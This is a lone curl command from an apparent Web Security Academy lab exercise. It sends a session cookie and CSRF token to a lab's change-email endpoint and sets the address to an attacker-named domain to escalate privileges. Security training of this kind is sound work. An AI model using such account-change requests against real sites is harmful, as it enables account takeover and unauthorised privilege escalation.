curl -s -D - "https://<lab-url>.web-security-academy.net/my-account/change-email" \
  -b "session=VXIPO7F2dFEm71lehFamANxPaZBuNWil" \
  -d "email=attacker@dontwannacry.com&csrf=LBFkV68EOwPGD35KMgEn91tQMufDrLCw"
